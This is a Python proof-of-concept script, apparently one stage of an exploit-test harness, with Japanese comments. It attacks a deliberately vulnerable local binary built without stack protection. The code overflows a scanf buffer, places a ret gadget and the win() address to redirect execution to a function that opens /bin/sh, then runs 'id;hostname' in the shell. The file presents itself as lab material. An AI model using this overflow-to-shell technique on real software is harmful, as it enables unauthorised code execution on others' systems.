"""exploit_win.py の段階。"""
from .common import *  # noqa: F401,F403

from . import marker as stage_marker
# -*- coding: utf-8 -*-
"""
hello_win ("ret2win" バックドア関数パターン) に対する PoC。

対象: cc -fno-stack-protector -no-pie -O0 -g -o hello_win hello_win.c
      （カナリア無効・PIE 無効。win() のアドレスが固定で分かる前提）

プログラム中の win() はどこからも呼ばれないが、scanf("%s") のオーバーフローで
saved RIP を win に書き換えれば実行できる。win は目印 "PWNED_RET2WIN" を出して
から system("/bin/sh") を起動する。

注意: win → system("/bin/sh") は 16 バイトスタック整列(movaps)を要求するので、
saved RIP の手前に ret ガジェットを 1 つ挟んで整列を合わせる(古典的なやつ)。

学習・検証目的のみ。
"""




BIN = "hello_win"
OFFSET = 264






def main():
    elf = ELF(binary(BIN), checksec=False)
    win = elf.sym["win"]
    ret = ROP(elf).find_gadget(["ret"])[0]      # 16B 整列用
    log.info("win = %#x, ret = %#x", win, ret)

    payload = flat_arch(b"A" * OFFSET, p64(ret), p64(win))
    assert not any(b in b"\t\n\x0b\x0c\r " for b in payload), "win/ret に空白バイト"

    m, s = pty.openpty()
    set_tty_canonical(s)   # ^D を EOF として使う（raw だと read が 0 を返さない）
    p = subprocess.Popen(argv(BIN), stdin=s, stdout=s, stderr=s, close_fds=True)
    # 親は slave を持たない。持ち続けると子が死んでも master に EOF/EIO が来ず、
    # read_for が自分のタイムアウトまで待ってしまう（実測: 子の死後 180 秒 blocked）。
    os.close(s)
    os.write(m, payload)
    time.sleep(0.1)
    os.write(m, b"\x04")          # payload を scanf に渡す
    time.sleep(0.1)
    read_for(m, 0.2)
    os.write(m, b"\x04")          # EOF → main ret → ret → win()
    time.sleep(0.3)
    os.write(m, f"id;hostname;echo${{IFS}}{stage_marker(7)}${{IFS}}OK\n".encode())
    time.sleep(0.4)
    out = read_for(m, 0.6)
    reap(p); os.close(m)

    body = out.decode(errors="replace")
    # "PWNED_RET2WIN" は win() （C 側）の出力なので台帳の外。段階の判定は台帳の marker で見る。
    ok = "PWNED_RET2WIN" in body and ("uid=" in body or f"{stage_marker(7)} OK" in body)
    log.success("ret2win 結果:\n%s", body.strip())
    log.success("win() 到達 & シェル: %s", ok)
    return ok


def run() -> bool:
    """段階を実行して成否だけを返す（CLI が RESULT 行を出す）。

    以前は main() が何も返さず、run() の「None は成功」で畳んでいたため、
    win() に届いていなくても PASS していた。いまは main() が bool を返す。
    """
    return bool(main())
